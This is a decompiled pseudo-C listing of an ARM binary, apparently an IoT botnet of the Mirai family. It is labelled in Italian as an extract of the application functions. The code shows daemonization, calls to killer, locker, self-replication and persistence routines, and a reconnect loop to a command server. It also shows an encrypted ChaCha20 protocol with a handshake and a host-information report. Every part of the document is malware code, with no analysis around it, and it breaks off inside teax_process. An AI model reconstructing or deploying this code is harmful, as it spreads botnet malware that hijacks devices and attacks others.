// Estratto: solo le funzioni applicative (libc statica esclusa)

// Function: main @ 00010340
// ---------------------------------------------------------

void main(int param_1,int param_2)

{
  char *pcVar1;
  long lVar2;
  int iVar3;
  __pid_t _Var4;
  uint uVar5;
  uint uVar6;
  int iVar7;
  size_t sVar8;
  ulong uVar9;
  int iVar10;
  uint extraout_r1;
  int extraout_r1_00;
  int extraout_r1_01;
  undefined4 extraout_r1_02;
  undefined4 extraout_r1_03;
  int iVar11;
  char *pcVar12;
  char *pcVar13;
  __sighandler_t p_Var14;
  int iVar15;
  int *piVar16;
  undefined1 *puVar17;
  undefined4 uVar18;
  int *piVar19;
  longlong lVar20;
  longlong lVar21;
  char *local_9c8;
  uint local_9b8;
  char local_9b0 [128];
  char acStack_930 [896];
  int local_5b0 [3];
  int local_5a4 [4];
  undefined4 uStack_594;
  undefined4 local_590;
  undefined4 uStack_58c;
  undefined4 uStack_588;
  undefined4 uStack_584;
  undefined4 local_580;
  undefined4 uStack_57c;
  undefined4 uStack_578;
  undefined4 uStack_574;
  char local_1ac [127];
  undefined1 uStack_12d;
  char local_12c [256];
  uint local_2c [2];
  
  pcVar12 = (char *)(DAT_00010810 + 0x1035e);
  local_2c[0] = **(uint **)(DAT_00010808 + 0x1034c + DAT_0001080c);
  pcVar1 = getenv(pcVar12);
  if (pcVar1 == (char *)0x0) {
    pcVar1 = (char *)(DAT_00010840 + 0x10574);
  }
  else {
    pcVar1 = getenv(pcVar12);
  }
  pcVar13 = (char *)(DAT_00010814 + 0x10384);
  pcVar12 = getenv(pcVar13);
  if ((pcVar12 == (char *)0x0) || (pcVar12 = getenv(pcVar13), pcVar12 == (char *)0x0)) {
    lVar2 = 0x965b;
  }
  else {
    lVar2 = strtol(pcVar12,(char **)0x0,10);
  }
  if (param_1 < 2) {
    p_Var14 = (__sighandler_t)(DAT_00010848 + 0x1059e);
    signal(2,p_Var14);
    signal(0xf,p_Var14);
    signal(1,(__sighandler_t)0x1);
    _Var4 = fork();
    if (-1 < _Var4) {
LAB_000103f6:
      if (_Var4 != 0) {
LAB_0001053c:
                    /* WARNING: Subroutine does not return */
        _exit(0);
      }
      setsid();
      _Var4 = fork();
      if (0 < _Var4) goto LAB_0001053c;
      close(0);
      close(1);
      close(2);
      pcVar12 = (char *)(DAT_00010824 + 0x10426);
      open64(pcVar12,0);
      open64(pcVar12,1);
      open64(pcVar12,1);
      if (1 < param_1) goto LAB_0001043e;
    }
LAB_00010454:
    local_9c8 = (char *)0x0;
  }
  else {
    pcVar12 = *(char **)(param_2 + 4);
    iVar3 = strcmp(pcVar12,(char *)(DAT_00010818 + 0x103b4));
    if (iVar3 == 0) {
      piVar19 = local_5b0;
      iVar7 = DAT_00010858 + 0x10600;
      local_5b0[0] = *(int *)(DAT_00010854 + 0x105fc);
      local_5b0[1] = *(undefined4 *)(DAT_00010854 + 0x10600);
      local_5b0[2] = *(undefined4 *)(DAT_00010854 + 0x10604);
      local_5a4[0] = *(undefined4 *)(DAT_00010854 + 0x10608);
      local_5a4[1] = *(undefined4 *)(DAT_00010854 + 0x1060c);
      local_5a4[2] = *(undefined4 *)(DAT_00010854 + 0x10610);
      local_5a4[3] = *(undefined4 *)(DAT_00010854 + 0x10614);
      uStack_594 = *(undefined4 *)(DAT_00010854 + 0x10618);
      local_590 = *(undefined4 *)(DAT_00010854 + 0x1061c);
      uStack_58c = *(undefined4 *)(DAT_00010854 + 0x10620);
      uStack_588 = *(undefined4 *)(DAT_00010854 + 0x10624);
      uStack_584 = *(undefined4 *)(DAT_00010854 + 0x10628);
      local_580 = *(undefined4 *)(DAT_00010854 + 0x1062c);
      uStack_57c = *(undefined4 *)(DAT_00010854 + 0x10630);
      uStack_578 = *(undefined4 *)(DAT_00010854 + 0x10634);
      uStack_574 = *(undefined4 *)(DAT_00010854 + 0x10638);
      iVar3 = 0;
      piVar16 = piVar19;
      do {
        pcVar1 = (char *)*piVar16;
        sVar8 = strlen(pcVar1);
        uVar5 = sVar8 >> 1;
        if (uVar5 != 0) {
          puVar17 = &uStack_12d;
          pcVar12 = pcVar1;
          do {
            local_1ac[0] = *pcVar12;
            pcVar13 = pcVar12 + 2;
            local_1ac[1] = pcVar12[1];
            local_1ac[2] = 0;
            uVar9 = strtoul(local_1ac,(char **)0x0,0x10);
            puVar17 = puVar17 + 1;
            *puVar17 = (char)uVar9;
            pcVar12 = pcVar13;
          } while (pcVar13 != pcVar1 + uVar5 * 2);
        }
        iVar10 = fasthash32(local_12c,uVar5,0xdeadbeef);
        lVar21 = fasthash64(local_12c,uVar5,DAT_00010800,DAT_00010804);
        iVar11 = piVar16[3];
        iVar15 = piVar16[1];
        uVar18 = (undefined4)*(longlong *)(piVar16 + 2);
        lVar20 = *(longlong *)(piVar16 + 2);
        if ((iVar10 == iVar15) && (lVar21 == CONCAT44(iVar11,uVar18))) {
          ___printf_chk(2,DAT_00010880 + 0x107e0,iVar3,uVar5,iVar10,iVar15,lVar21,uVar18,iVar11,
                        DAT_0001087c + 0x107dc);
        }
        else {
          ___printf_chk(2,iVar7,iVar3,uVar5,iVar10,iVar15,lVar21,uVar18,iVar11,
                        DAT_0001085c + 0x106b4);
          if ((iVar10 != iVar15) || (lVar21 != lVar20)) {
            uVar5 = 1;
            goto LAB_000106ea;
          }
        }
        iVar3 = iVar3 + 1;
        piVar16 = piVar16 + 4;
      } while (iVar3 != 4);
      uVar5 = 0;
LAB_000106ea:
      iVar3 = DAT_00010864;
      iVar7 = DAT_00010864 + 0x10720;
      iVar10 = DAT_00010868 + 0x10708;
      iVar11 = 0;
      local_9b8 = 0;
      do {
        pcVar1 = (char *)*piVar19;
        sVar8 = strlen(pcVar1);
        chacha20_encrypt(iVar3 + 0x1072c,1,iVar7,pcVar1,local_1ac,sVar8);
        if (sVar8 != 0) {
          iVar15 = 0x100;
          pcVar1 = local_1ac;
          do {
            pcVar12 = pcVar1 + 1;
            __snprintf_chk((int)local_2c - iVar15,iVar15,2,iVar15,iVar10,*pcVar1);
            iVar15 = iVar15 + -2;
            pcVar1 = pcVar12;
          } while (local_1ac + sVar8 != pcVar12);
        }
        iVar15 = strcmp(local_12c,(char *)piVar19[1]);
        if (iVar15 == 0) {
          ___printf_chk(2,DAT_0001086c + 0x10792,iVar11,sVar8,local_12c,DAT_00010870 + 0x10794);
          uVar18 = extraout_r1_02;
        }
        else {
          ___printf_chk(2,DAT_00010878 + 0x107c6,iVar11,sVar8,local_12c,DAT_00010874 + 0x107c2);
          local_9b8 = 1;
          uVar18 = extraout_r1_03;
        }
        iVar11 = iVar11 + 1;
        piVar19 = piVar19 + 2;
      } while (iVar11 != 3);
      lVar20 = CONCAT44(uVar18,local_9b8 | uVar5);
      goto LAB_00010576;
    }
    iVar3 = strcmp(pcVar12,(char *)(DAT_0001081c + 0x103c8));
    if (iVar3 == 0) {
      lVar20 = qv3_persist_install();
      if ((int)lVar20 != 0) {
        lVar20 = CONCAT44((int)((ulonglong)lVar20 >> 0x20),1);
      }
      goto LAB_00010576;
    }
    p_Var14 = (__sighandler_t)(DAT_00010820 + 0x103da);
    signal(2,p_Var14);
    signal(0xf,p_Var14);
    signal(1,(__sighandler_t)0x1);
    _Var4 = fork();
    if (-1 < _Var4) goto LAB_000103f6;
LAB_0001043e:
    local_9c8 = *(char **)(param_2 + 4);
    iVar3 = strcmp(local_9c8,(char *)(DAT_00010828 + 0x1044a));
    if ((iVar3 == 0) || (iVar3 = strcmp(local_9c8,(char *)(DAT_00010850 + 0x105e4)), iVar3 == 0))
    goto LAB_00010454;
  }
  qv3_killer_protect();
  qv3_killer_run();
  qv3_locker_run();
  iVar3 = access((char *)(DAT_0001082c + 0x1046c),0);
  if ((iVar3 == 0) || (iVar3 = access((char *)(DAT_0001084c + 0x105c6),0), iVar3 == 0)) {
    qv3_selfrep_run();
  }
  iVar3 = DAT_00010830;
  setpriority(PRIO_PROCESS,0,10);
  uVar5 = __time64(0);
  uVar6 = getpid();
  srandom(uVar6 ^ uVar5);
  uVar5 = rand();
  prctl(0xf,*(undefined4 *)(DAT_00010834 + 0x104aa + (uVar5 & 7) * 4),0,0,0);
  local_9b0[0] = '\0';
  snprintf(local_9b0,0x80,(char *)(iVar3 + 0x104b2),pcVar1);
  uVar18 = 1;
  local_5b0[0] = *(int *)(DAT_00010838 + 0x104d8);
  local_5b0[1] = *(undefined4 *)(DAT_00010838 + 0x104dc);
  local_5b0[2] = *(undefined4 *)(DAT_00010838 + 0x104e0);
  local_5a4[0]._0_2_ = (ushort)(byte)*(undefined4 *)(DAT_00010838 + 0x104e4);
  iVar7 = strcmp((char *)local_5b0,pcVar1);
  if (iVar7 != 0) {
    uVar18 = 2;
    snprintf(acStack_930,0x80,(char *)(iVar3 + 0x104b2),local_5b0);
  }
  uVar5 = 2;
  iVar3 = 0;
  piVar16 = (int *)(DAT_0001083c + 0x104f8);
  while( true ) {
    lVar20 = __time64(0);
    run(local_9b0 + iVar3 * 0x80,lVar2,local_9c8);
    if (*piVar16 != 0) break;
    lVar21 = __time64();
    if ((int)((ulonglong)(lVar21 - lVar20) >> 0x20) < (int)(uint)((uint)(lVar21 - lVar20) < 0x3d)) {
      __aeabi_idivmod(iVar3 + 1,uVar18);
      sleep(uVar5);
      iVar3 = extraout_r1_01;
      if ((int)uVar5 < 0xc) {
        uVar5 = uVar5 + 2;
      }
    }
    else {
      __aeabi_idivmod(iVar3 + 1,uVar18);
      uVar5 = 4;
      sleep(2);
      iVar3 = extraout_r1_00;
    }
  }
  lVar20 = (ulonglong)extraout_r1 << 0x20;
LAB_00010576:
  uVar5 = **(uint **)(DAT_00010844 + 0x1057e + DAT_0001080c) ^ local_2c[0];
  if (uVar5 == 0) {
    return;
  }
                    /* WARNING: Subroutine does not return */
  __stack_chk_fail((int)lVar20,(int)((ulonglong)lVar20 >> 0x20),uVar5,0);
}


// ---------------------------------------------------------
// Function: qv3_connect @ 00010e9c
// ---------------------------------------------------------

undefined4 qv3_connect(int *param_1,char *param_2,undefined4 param_3)

{
  addrinfo *paVar1;
  int iVar2;
  int iVar3;
  undefined4 uVar4;
  addrinfo *local_70;
  undefined4 local_6c;
  undefined4 local_68;
  undefined4 uStack_64;
  undefined4 local_60;
  undefined4 uStack_5c;
  addrinfo aStack_58;
  char acStack_34 [16];
  int local_24;
  
  local_70 = (addrinfo *)0x0;
  local_24 = **(int **)(DAT_00010fa8 + 0x10eb0 + DAT_00010fac);
  memset(&aStack_58,0,0x20);
  aStack_58.ai_family = 2;
  aStack_58.ai_socktype = 1;
  __snprintf_chk(acStack_34,0x10,2,0x10,DAT_00010fb0 + 0x10edc,param_3);
  iVar2 = getaddrinfo(param_2,acStack_34,&aStack_58,&local_70);
  paVar1 = local_70;
  if (iVar2 == 0) {
    for (; paVar1 != (addrinfo *)0x0; paVar1 = paVar1->ai_next) {
      iVar2 = socket(paVar1->ai_family,paVar1->ai_socktype,paVar1->ai_protocol);
      if (-1 < iVar2) {
        iVar3 = connect(iVar2,paVar1->ai_addr,paVar1->ai_addrlen);
        if (iVar3 == 0) {
          local_68 = 0xf;
          uStack_64 = 0;
          local_60 = 0;
          uStack_5c = 0;
          setsockopt(iVar2,1,0x42,&local_68,0x10);
          setsockopt(iVar2,1,0x43,&local_68,0x10);
          local_6c = 1;
          setsockopt(iVar2,1,9,&local_6c,4);
          *param_1 = iVar2;
          freeaddrinfo(local_70);
          param_1[0xc] = 0;
          param_1[0xd] = 0;
          uVar4 = 0;
          goto LAB_00010f2a;
        }
        close(iVar2);
      }
    }
    freeaddrinfo(local_70);
  }
  uVar4 = 0xffffffff;
LAB_00010f2a:
  if (**(int **)(DAT_00010fb4 + 0x10f32 + DAT_00010fac) != local_24) {
                    /* WARNING: Subroutine does not return */
    __stack_chk_fail();
  }
  return uVar4;
}


// ---------------------------------------------------------
// Function: qv3_close @ 00010fb8
// ---------------------------------------------------------

void qv3_close(int *param_1)

{
  if (*param_1 < 0) {
    return;
  }
  close(*param_1);
  *param_1 = -1;
  return;
}


// ---------------------------------------------------------
// Function: qv3_write @ 00010fd0
// ---------------------------------------------------------

undefined4 qv3_write(int *param_1,uint param_2,int param_3,size_t param_4)

{
  uint uVar1;
  void *__ptr;
  void *__ptr_00;
  void *__ptr_01;
  ssize_t sVar2;
  undefined1 *puVar3;
  uint uVar4;
  uint uVar5;
  undefined4 uVar6;
  int iVar7;
  uint uVar8;
  size_t __size;
  uint local_3c;
  uint local_38;
  undefined1 auStack_34 [8];
  int local_2c;
  
  local_2c = **(int **)(DAT_00011260 + 0x10fe2 + DAT_00011268);
  iVar7 = *(int *)(DAT_00011264 + 0x10fe4) * 0x41c64e6d + 0x3039;
  *(int *)(DAT_00011264 + 0x10fe4) = iVar7;
  uVar8 = ((uint)(iVar7 * 0x100) >> 0x18) % 0x71;
  __size = uVar8 + 0x10;
  local_3c = param_2 & 0xff | __size * 0x100 | ((param_4 << 0x10) >> 0x18) << 0x10 | param_4 << 0x18
  ;
  iVar7 = param_3;
  if (param_3 == 0) {
    iVar7 = DAT_00011280 + 0x111fe;
  }
  uVar1 = fasthash32(iVar7,param_4,0xdeadbeef);
  local_38 = uVar1 << 0x18 | (uVar1 >> 8 & 0xff) << 0x10 | (uVar1 >> 0x10 & 0xff) << 8 |
             uVar1 >> 0x18;
  if (param_1[0xd] == 0) {
    __ptr = malloc(__size);
    if (__ptr == (void *)0x0) goto LAB_00011246;
    puVar3 = (undefined1 *)((int)__ptr + -1);
    iVar7 = *(int *)(DAT_00011278 + 0x11194);
    do {
      iVar7 = iVar7 * 0x41c64e6d + 0x3039;
      puVar3 = puVar3 + 1;
      *puVar3 = (char)((uint)(iVar7 * 2) >> 0x11);
    } while (puVar3 != (undefined1 *)((int)__ptr + uVar8 + 0xf));
    uVar5 = param_4 + 8 + __size;
    uVar1 = uVar5;
    if (uVar5 == 0) {
      uVar1 = 1;
    }
    *(int *)(DAT_0001127c + 0x111bc) = iVar7;
    __ptr_01 = malloc(uVar1);
    if (__ptr_01 == (void *)0x0) {
      uVar6 = 0xffffffff;
      __ptr_00 = (void *)0x0;
      goto LAB_0001114a;
    }
    __memcpy_chk(__ptr_01,&local_3c,8,uVar1);
    uVar4 = uVar5;
    if (uVar5 < 8) {
      uVar4 = 8;
    }
    __memcpy_chk((int)__ptr_01 + 8,__ptr,__size,uVar4 - 8);
    if (param_4 != 0) {
      uVar8 = uVar8 + 0x18;
      if (uVar8 < uVar1) {
        iVar7 = uVar1 - uVar8;
      }
      else {
        iVar7 = 0;
      }
      __memcpy_chk(uVar8 + (int)__ptr_01,param_3,param_4,iVar7);
    }
    __ptr_00 = (void *)0x0;
  }
  else {
    chacha20_encrypt(param_1 + 1,1,param_1 + 9,&local_3c,auStack_34,8);
    __ptr = malloc(__size);
    if (__ptr == (void *)0x0) {
LAB_00011246:
      __ptr_01 = (void *)0x0;
      uVar6 = 0xffffffff;
      __ptr_00 = (void *)0x0;
      __ptr = (void *)0x0;
      goto LAB_0001114a;
    }
    puVar3 = (undefined1 *)((int)__ptr + -1);
    iVar7 = *(int *)(DAT_0001126c + 0x110a0);
    do {
      iVar7 = iVar7 * 0x41c64e6d + 0x3039;
      puVar3 = puVar3 + 1;
      *puVar3 = (char)((uint)(iVar7 * 2) >> 0x11);
    } while (puVar3 != (undefined1 *)((int)__ptr + uVar8 + 0xf));
    *(int *)(DAT_00011270 + 0x110c2) = iVar7;
    if (param_4 == 0) {
      __ptr_00 = (void *)0x0;
    }
    else {
      __ptr_00 = malloc(param_4);
      if (__ptr_00 == (void *)0x0) {
        uVar6 = 0xffffffff;
        __ptr_01 = (void *)0x0;
        goto LAB_0001114a;
      }
      chacha20_encrypt(param_1 + 1,1,param_1 + 9,param_3,__ptr_00,param_4);
    }
    uVar5 = param_4 + 8 + __size;
    uVar1 = uVar5;
    if (uVar5 == 0) {
      uVar1 = 1;
    }
    __ptr_01 = malloc(uVar1);
    if (__ptr_01 == (void *)0x0) {
LAB_00011146:
      uVar6 = 0xffffffff;
      goto LAB_0001114a;
    }
    __memcpy_chk(__ptr_01,auStack_34,8,uVar1);
    uVar4 = uVar5;
    if (uVar5 < 8) {
      uVar4 = 8;
    }
    __memcpy_chk((int)__ptr_01 + 8,__ptr,__size,uVar4 - 8);
    if (param_4 != 0) {
      uVar8 = uVar8 + 0x18;
      if (uVar1 < uVar8) {
        iVar7 = 0;
      }
      else {
        iVar7 = uVar1 - uVar8;
      }
      __memcpy_chk(uVar8 + (int)__ptr_01,__ptr_00,param_4,iVar7);
    }
  }
  if (uVar5 != 0) {
    uVar8 = 0;
    do {
      sVar2 = send(*param_1,(void *)((int)__ptr_01 + uVar8),uVar5 - uVar8,0);
      if (sVar2 < 1) goto LAB_00011146;
      uVar8 = uVar8 + sVar2;
    } while (uVar8 < uVar5);
  }
  uVar6 = 0;
LAB_0001114a:
  free(__ptr);
  free(__ptr_00);
  free(__ptr_01);
  if (**(int **)(DAT_00011274 + 0x11164 + DAT_00011268) != local_2c) {
                    /* WARNING: Subroutine does not return */
    __stack_chk_fail();
  }
  return uVar6;
}


// ---------------------------------------------------------
// Function: qv3_read @ 00011284
// ---------------------------------------------------------

undefined4 qv3_read(int param_1,undefined1 *param_2,void *param_3,uint *param_4,uint param_5)

{
  ushort uVar1;
  uint uVar2;
  int iVar3;
  uint __size;
  void *__ptr;
  uint uVar4;
  undefined4 uVar5;
  uint uVar6;
  void *__src;
  uint local_3c;
  uint uStack_38;
  undefined4 local_34;
  uint local_30;
  int local_2c;
  
  local_2c = **(int **)(DAT_000113c0 + 0x11294 + DAT_000113c4);
  iVar3 = read_exact(param_1,&local_3c,8,0);
  if (iVar3 == 0) {
    if (*(int *)(param_1 + 0x34) == 0) {
      local_34 = local_3c;
      local_30 = uStack_38;
    }
    else {
      chacha20_xor(param_1 + 4,1,param_1 + 0x24,&local_3c,&local_34,8);
    }
    uVar2 = local_30;
    *param_2 = (undefined1)local_34;
    uVar4 = local_34 >> 8 & 0xff;
    uVar1 = local_34._2_2_;
    uVar6 = (uint)local_34._2_2_;
    if (uVar4 < 0x81) {
      __size = uVar4;
      if (uVar4 == 0) {
        __size = 1;
      }
      __ptr = malloc(__size);
      if (__ptr != (void *)0x0) {
        iVar3 = read_exact(param_1,__ptr,uVar4);
        if (iVar3 == 0) {
          if (uVar6 == 0) {
            *param_4 = 0;
            uVar5 = 0;
            __src = (void *)0x0;
          }
          else {
            uVar4 = (uVar6 & 0xff) << 8 | (uint)(uVar1 >> 8);
            if ((param_5 < uVar4) || (__src = malloc(uVar4), __src == (void *)0x0))
            goto LAB_00011332;
            iVar3 = read_exact(param_1,__src,uVar4);
            if (iVar3 == 0) {
              if (*(int *)(param_1 + 0x34) != 0) {
                chacha20_xor(param_1 + 4,1,param_1 + 0x24,__src,__src,uVar4);
              }
              uVar6 = fasthash32(__src,uVar4,0xdeadbeef);
              if (uVar6 == (uVar2 << 0x18 | (uVar2 >> 8 & 0xff) << 0x10 |
                            (uVar2 >> 0x10 & 0xff) << 8 | uVar2 >> 0x18)) {
                memcpy_ifunc(param_3,__src,uVar4);
                *param_4 = uVar4;
                uVar5 = 0;
                goto LAB_00011300;
              }
            }
            uVar5 = 0xffffffff;
          }
        }
        else {
LAB_00011332:
          uVar5 = 0xffffffff;
          __src = (void *)0x0;
        }
LAB_00011300:
        free(__ptr);
        free(__src);
        goto LAB_0001130c;
      }
    }
  }
  uVar5 = 0xffffffff;
LAB_0001130c:
  if (**(int **)(DAT_000113c8 + 0x11314 + DAT_000113c4) == local_2c) {
    return uVar5;
  }
                    /* WARNING: Subroutine does not return */
  __stack_chk_fail();
}


// ---------------------------------------------------------
// Function: qv3_handshake @ 000113cc
// ---------------------------------------------------------

/* WARNING: Restarted to delay deadcode elimination for space: stack */

void qv3_handshake(int *param_1)

{
  undefined2 uVar1;
  int iVar2;
  size_t sVar3;
  size_t sVar4;
  undefined4 uVar5;
  undefined4 extraout_r1;
  undefined4 uVar6;
  uint uVar7;
  uint uVar8;
  int iVar9;
  bool bVar10;
  undefined8 uVar11;
  char local_345;
  uint local_344;
  socklen_t local_340;
  sockaddr sStack_33c;
  uint local_32c;
  int local_328;
  int iStack_324;
  int iStack_320;
  int iStack_31c;
  int local_318;
  int iStack_314;
  int iStack_310;
  int iStack_30c;
  int local_300;
  int iStack_2fc;
  int iStack_2f8;
  undefined1 auStack_2f4 [200];
  uint local_22c [4];
  uint uStack_21c;
  uint uStack_218;
  undefined1 auStack_214 [2];
  undefined2 auStack_212 [243];
  uint local_2c;
  
  local_2c = **(uint **)(DAT_0001165c + 0x113da + DAT_00011660);
  local_344 = 0;
  uVar11 = qv3_write(param_1,0,0);
  uVar6 = (undefined4)((ulonglong)uVar11 >> 0x20);
  if ((int)uVar11 == 0) {
    uVar11 = qv3_read(param_1,&local_345,&local_32c,&local_344,0x100);
    uVar7 = local_344;
    uVar6 = (undefined4)((ulonglong)uVar11 >> 0x20);
    if ((((int)uVar11 == 0) && (local_345 == '\x01')) && (7 < local_344)) {
      uVar8 = (local_32c << 0x18 | (local_32c >> 8 & 0xff) << 0x10 | (local_32c >> 0x10 & 0xff) << 8
              | local_32c >> 0x18) + 0xc;
      bVar10 = local_344 == uVar8;
      if (uVar8 <= local_344) {
        bVar10 = local_32c == 0x20000000;
      }
      if (bVar10) {
        param_1[1] = local_328;
        param_1[2] = iStack_324;
        param_1[3] = iStack_320;
        param_1[4] = iStack_31c;
        param_1[5] = local_318;
        param_1[6] = iStack_314;
        param_1[7] = iStack_310;
        param_1[8] = iStack_30c;
        teax_encrypt(param_1 + 1,0x20);
        uVar6 = extraout_r1;
        if (0x3b < uVar7) {
          param_1[9] = local_300;
          param_1[10] = iStack_2fc;
          param_1[0xb] = iStack_2f8;
          teax_encrypt(param_1 + 9,0xc,iStack_2f8,auStack_2f4);
          param_1[0xc] = 1;
          param_1[0xd] = 1;
          uVar11 = qv3_write(param_1,2,0,0);
          uVar6 = (undefined4)((ulonglong)uVar11 >> 0x20);
          if ((int)uVar11 == 0) {
            uVar11 = qv3_read(param_1,&local_345,&local_32c,&local_344,0x100);
            uVar6 = (undefined4)((ulonglong)uVar11 >> 0x20);
            if (((int)uVar11 == 0) && (local_345 == '\x02')) {
              param_1[0xc] = 2;
              local_340 = 0x10;
              iVar2 = getsockname(*param_1,&sStack_33c,&local_340);
              local_22c[0] = 0;
              if (iVar2 == 0) {
                local_22c[0] = sStack_33c.sa_data._2_4_ & 0xff |
                               ((uint)sStack_33c.sa_data._2_4_ >> 8 & 0xff) << 8 |
                               ((uint)sStack_33c.sa_data._2_4_ >> 0x10 & 0xff) << 0x10 |
                               sStack_33c.sa_data._2_4_ & 0xff000000;
              }
              sVar3 = strlen((char *)(param_1 + 0xe));
              local_22c[1] = sVar3 << 0x18 | (sVar3 >> 8 & 0xff) << 0x10 |
                             (sVar3 >> 0x10 & 0xff) << 8 | sVar3 >> 0x18;
              __memcpy_chk(local_22c + 2,param_1 + 0xe,sVar3,0x1f8);
              uVar7 = param_1[0x1e];
              *(uint *)((int)(local_22c + 2) + sVar3) =
                   uVar7 << 0x18 | (uVar7 >> 8 & 0xff) << 0x10 | (uVar7 >> 0x10 & 0xff) << 8 |
                   uVar7 >> 0x18;
              sVar4 = strlen((char *)(param_1 + 0x1f));
              uVar7 = sVar3 + 0x10;
              if (uVar7 < 0x200) {
                iVar2 = 0x200 - uVar7;
              }
              else {
                iVar2 = 0;
              }
              *(size_t *)((int)local_22c + sVar3 + 0xc) =
                   sVar4 << 0x18 | (sVar4 >> 8 & 0xff) << 0x10 | (sVar4 >> 0x10 & 0xff) << 8 |
                   sVar4 >> 0x18;
              __memcpy_chk((int)local_22c + uVar7,param_1 + 0x1f,sVar4,iVar2);
              sVar3 = strlen((char *)(param_1 + 0x3f));
              uVar8 = sVar4 + uVar7 + 4;
              if (uVar8 < 0x200) {
                iVar2 = 0x200 - uVar8;
              }
              else {
                iVar2 = 0;
              }
              *(size_t *)((int)local_22c + sVar4 + uVar7) =
                   sVar3 << 0x18 | (sVar3 >> 8 & 0xff) << 0x10 | (sVar3 >> 0x10 & 0xff) << 8 |
                   sVar3 >> 0x18;
              __memcpy_chk((int)local_22c + uVar8,param_1 + 0x3f,sVar3,iVar2);
              sVar4 = strlen((char *)(param_1 + 0x5f));
              uVar7 = sVar3 + uVar8 + 4;
              if (uVar7 < 0x200) {
                iVar2 = 0x200 - uVar7;
              }
              else {
                iVar2 = 0;
              }
              *(size_t *)((int)local_22c + sVar3 + uVar8) =
                   sVar4 << 0x18 | (sVar4 >> 8 & 0xff) << 0x10 | (sVar4 >> 0x10 & 0xff) << 8 |
                   sVar4 >> 0x18;
              __memcpy_chk((int)local_22c + uVar7,param_1 + 0x5f,sVar4,iVar2);
              iVar9 = sVar4 + uVar7;
              iVar2 = param_1[0x7f];
              uVar1 = *(undefined2 *)((int)param_1 + 0x1fe);
              *(char *)((int)local_22c + iVar9) = (char)((ushort)(short)iVar2 >> 8);
              auStack_214[iVar9 + -0x17] = (char)(short)iVar2;
              *(undefined2 *)((int)local_22c + iVar9 + 2) = uVar1;
              uVar11 = qv3_write(param_1,3,local_22c,iVar9 + 4);
              uVar6 = (undefined4)((ulonglong)uVar11 >> 0x20);
              if ((int)uVar11 == 0) {
                uVar11 = qv3_read(param_1,&local_345,&local_32c,&local_344,0x100);
                uVar6 = (undefined4)((ulonglong)uVar11 >> 0x20);
                if (((int)uVar11 == 0) && (local_345 == '\x03')) {
                  uVar7 = local_344;
                  if (3 < local_344) {
                    uVar7 = local_32c << 0x18 | (local_32c >> 8 & 0xff) << 0x10 |
                            (local_32c >> 0x10 & 0xff) << 8 | local_32c >> 0x18;
                  }
                  if (3 < local_344) {
                    param_1[0x80] = uVar7;
                  }
                  param_1[0xc] = 3;
                  uVar5 = 0;
                  goto LAB_00011618;
                }
              }
            }
          }
        }
      }
    }
  }
  uVar5 = 0xffffffff;
LAB_00011618:
  uVar7 = **(uint **)(DAT_00011664 + 0x11620 + DAT_00011660) ^ local_2c;
  if (uVar7 == 0) {
    return;
  }
                    /* WARNING: Subroutine does not return */
  __stack_chk_fail(uVar5,uVar6,uVar7,0);
}


// ---------------------------------------------------------
// Function: qv3_report_speed @ 00011668
// ---------------------------------------------------------

void qv3_report_speed(undefined4 param_1)

{
  uint uVar1;
  uint uVar2;
  double in_d0;
  undefined8 uVar3;
  undefined4 local_34;
  undefined4 local_30;
  undefined4 uStack_2c;
  undefined1 local_28;
  uint local_27;
  uint local_23;
  int local_14;
  
  local_14 = **(int **)(DAT_000116f8 + 0x11676 + DAT_000116fc);
  uVar3 = __fixunsdfdi(SUB84(in_d0 * DAT_000116f0,0),
                       (int)((ulonglong)(in_d0 * DAT_000116f0) >> 0x20),DAT_000116f8 + 0x11676,0);
  uVar2 = (uint)((ulonglong)uVar3 >> 0x20);
  uVar1 = (uint)uVar3;
  local_34 = 0x9000000;
  local_23 = uVar1 << 0x18 | (uVar1 >> 8 & 0xff) << 0x10 | (uVar1 >> 0x10 & 0xff) << 8 |
             uVar1 >> 0x18;
  local_27 = uVar2 >> 0x18 | (uVar2 >> 0x10 & 0xff) << 8 | (uVar2 >> 8 & 0xff) << 0x10 |
             uVar2 << 0x18;
  local_30 = *(undefined4 *)(DAT_00011700 + 0x116ac);
  uStack_2c = *(undefined4 *)(DAT_00011700 + 0x116b0);
  local_28 = (undefined1)*(undefined4 *)(DAT_00011700 + 0x116b4);
  qv3_write(param_1,0xca,&local_34,0x15);
  if (**(int **)(DAT_00011704 + 0x116da + DAT_000116fc) == local_14) {
    return;
  }
                    /* WARNING: Subroutine does not return */
  __stack_chk_fail();
}


// ---------------------------------------------------------
// Function: teax_process @ 00011be8
// ---------------------------------------------------------

void teax_process(int param_1,int param_2,int param_3)

{
  byte bVar1;
  byte bVar2;
  uint uVar3;
  void *pvVar4;
  uint uVar5;
  byte *pbVar6;
  uint uVar7;
  byte bVar8;
  byte *pbVar9;
  uint uVar10;
  uint uVar11;
  byte *pbVar12;
  byte *pbVar13;
  int iVar14;
  undefined4 local_244;
  uint local_240 [63];
  byte bStack_141;
  undefined4 local_140;
  undefined4 uStack_13c;
  undefined4 local_138;
  undefined4 uStack_134;
  undefined1 auStack_12c [256];
  int local_2c;
  
  local_140 = DAT_00011d98;
  uStack_13c = DAT_00011d9c;
  pbVar12 = (byte *)((int)&local_244 + 3);
  pbVar13 = (byte *)((int)local_240 + 0xff);
  local_2c = **(int **)(DAT_00011da8 + 0x11bfc + DAT_00011dac);
  local_138 = DAT_00011da0;
  uStack_134 = DAT_00011da4;
  bVar8 = 0xd;
  pbVar9 = pbVar12;
  do {
    pbVar9 = pbVar9 + 1;
    *pbVar9 = bVar8;
    bVar8 = bVar8 + 0xa7;
  } while (pbVar13 != pbVar9);
  uVar11 = 0;
  pbVar9 = pbVar12;
  do {
    pbVar6 = pbVar9 + 1;
    pbVar9 = pbVar9 + 1;
    bVar8 = *pbVar9;
    uVar11 = (local_240[((uint)pbVar6 & 3) + 0x40] >> ((uint)pbVar6 & 0x1f)) + (uint)bVar8 + uVar11
             & 0xff;
    *pbVar9 = *(byte *)((int)local_240 + uVar11);
    *(byte *)((int)local_240 + uVar11) = bVar8;
  } while (pbVar13 != pbVar9);
  iVar14 = -(int)local_240;
  uVar3 = 0xe0a4cbd6;
  local_244 = 5 - (int)local_240;
  do {
    iVar14 = iVar14 + 1;
    pbVar9 = pbVar12;
    do {
      pbVar6 = pbVar9 + iVar14;
      uVar3 = uVar3 * 0x41c64e6d + 0x3039;
      pbVar9 = pbVar9 + 1;
      bVar8 = *pbVar9;
      uVar7 = (uint)bVar8 ^ local_240[((uint)pbVar6 & 3) + 0x40] ^ uVar3;
      bVar2 = (byte)uVar7;
      *pbVar9 = bVar2;
